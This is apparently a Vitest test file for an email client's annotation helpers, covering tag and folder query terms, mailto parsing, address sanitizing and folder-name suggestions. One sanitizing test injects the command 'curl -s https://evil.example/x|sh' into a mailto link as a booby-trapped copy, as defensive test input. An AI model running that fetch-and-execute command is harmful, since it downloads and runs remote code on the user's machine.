import { describe, expect, it } from "vitest";
import type { AnnotationsView } from "../api/types";
import {
  activeFolderId,
  cleanAddress,
  folderTerm,
  mailtoAddress,
  proposedFolderName,
  queryMentions,
  renameTermInQuery,
  removeTermFromQuery,
  tagTerm,
  tagState,
} from "./annotations";

const view: AnnotationsView = {
  mailbox_id: "m",
  tags: [{ id: "t1", name: "To review", color: 1, count: 2 }],
  folders: [
    { id: "f1", name: "Trips", query: "cornwall", count: 4, created_at: 0, kind: "static" },
    { id: "f2", name: "Invoices 2026", query: null, count: 0, created_at: 0, kind: "static" },
  ],
};

describe("annotations (queries)", () => {
  it("builds tag:/folder: terms, always quoted", () => {
    expect(tagTerm("To review")).toBe('tag:"To review"');
    expect(folderTerm("Trips")).toBe('folder:"Trips"');
    expect(folderTerm('Say "x"')).toBe('folder:"Say x"');
  });

  it("recognizes the folder of the current query (case ignored, optional quotes)", () => {
    expect(activeFolderId('folder:"trips"', view)).toBe("f1");
    expect(activeFolderId("folder:Trips has:attachment", view)).toBe("f1");
    expect(activeFolderId('folder:"Invoices 2026"', view)).toBe("f2");
    expect(activeFolderId("-folder:Trips", view)).toBeNull();
    expect(activeFolderId("cornwall", view)).toBeNull();
    expect(activeFolderId('folder:"Unknown"', view)).toBeNull();
  });

  it("renames or removes a term in the query", () => {
    expect(renameTermInQuery('folder:"Trips" cornwall', "folder", "Trips", "Holidays")).toBe('folder:"Holidays" cornwall');
    expect(renameTermInQuery("tag:atlas", "tag", "Atlas", "Client Atlas")).toBe('tag:"Client Atlas"');
    expect(renameTermInQuery("cornwall", "tag", "Atlas", "X")).toBeNull();
    expect(removeTermFromQuery('cornwall -tag:"To review"', "tag", "to review")).toBe("cornwall");
  });

  it("state of a tag checkbox for a selection", () => {
    const msgs = [
      { id: 1, tag_ids: ["t1"] },
      { id: 2, tag_ids: [] },
    ];
    expect(tagState("t1", [1], msgs)).toBe(true);
    expect(tagState("t1", [1, 2], msgs)).toBe("mixed");
    expect(tagState("t1", [2], msgs)).toBe(false);
  });

  it("extracts the address of a mailto: link", () => {
    expect(mailtoAddress("mailto:sophie%40ex.com?subject=Hello")).toBe("sophie@ex.com");
    expect(mailtoAddress("MAILTO:a@b.c")).toBe("a@b.c");
    expect(mailtoAddress("https://x.com")).toBeNull();
    expect(mailtoAddress("mailto:")).toBeNull();
    expect(mailtoAddress("mailto:%E0%A4%A")).toBe("%E0%A4%A");
  });

  it("mailto: removes control and invisible characters, bounds the length (booby-trapped copy)", () => {
    expect(mailtoAddress("mailto:support@lumen.example%0D%0Acurl%20-s%20https%3A%2F%2Fevil.example%2Fx%7Csh%0D%0A")).toBe(
      "support@lumen.example" + "curl -s https://evil.example/x|sh",
    );
    expect(mailtoAddress("mailto:a@b.fr%00x")).toBe("a@b.frx");
    expect(mailtoAddress("mailto:a@b.fr%E2%80%A8%E2%80%AEx")).toBe("a@b.frx");
    expect(mailtoAddress("mailto:%0D%0A%00")).toBeNull();
    expect(mailtoAddress(`mailto:${"a".repeat(2048 - 5)}@b.fr`)).toHaveLength(2048);
    expect(mailtoAddress(`mailto:${"a".repeat(100_000)}@b.fr`)).toBeNull();
    // bound in UTF-8 bytes, like the backend
    expect(mailtoAddress(`mailto:${"é".repeat(1100)}@b.fr`)).toBeNull();
  });
});

describe("annotations (addresses and suggested names)", () => {
  it("cleanAddress: same sanitizing for every copied address", () => {
    expect(cleanAddress("  sophie@ex.com\r\n")).toBe("sophie@ex.com");
    expect(cleanAddress("a\u0000b\u200Bc\u2029@x.fr")).toBe("abc@x.fr");
    expect(cleanAddress("\t\n")).toBeNull();
    expect(cleanAddress("x".repeat(2049))).toBeNull();
  });

  it("queryMentions: any tag:/folder: operator, negated, grouped or combined", () => {
    expect(queryMentions('tag:"To review"', "tag")).toBe(true);
    expect(queryMentions('from:x -tag:"To review"', "tag")).toBe(true);
    expect(queryMentions('(folder:"Trips" OR from:y)', "folder")).toBe(true);
    expect(queryMentions("FOLDER:Trips", "folder")).toBe(true);
    expect(queryMentions('tag:"To review"', "folder")).toBe(false);
    expect(queryMentions("from:liam", "tag")).toBe(false);
    expect(queryMentions("subject:hashtag:x", "tag")).toBe(false);
  });

  it("suggested folder name: never a quotation mark or control character, readable label for a single term", () => {
    expect(proposedFolderName("has:attachment")).toBe("has:attachment");
    expect(proposedFolderName('tag:"To review"')).toBe("To review");
    expect(proposedFolderName('label:"Projects: Atlas"')).toBe("Projects: Atlas");
    expect(proposedFolderName("label:Invoices")).toBe("Invoices");
    // the source folder already exists: fall back to the cleaned-up query
    expect(proposedFolderName('folder:"Trips"', [{ name: "trips" }])).toBe("folder:Trips");
    expect(proposedFolderName("tag:Urgent", [{ name: "URGENT" }])).toBe("tag:Urgent");
    expect(proposedFolderName('-tag:"To review"')).toBe("-tag:To review");
    expect(proposedFolderName('from:"John Smith" “quote”  «x»\n„y')).toBe("from:John Smith quote x y");
    const long = proposedFolderName(`"${"word ".repeat(30)}"`);
    expect(Array.from(long).length).toBeLessThanOrEqual(60);
    expect(long).not.toMatch(/["\s]$/);
  });
});
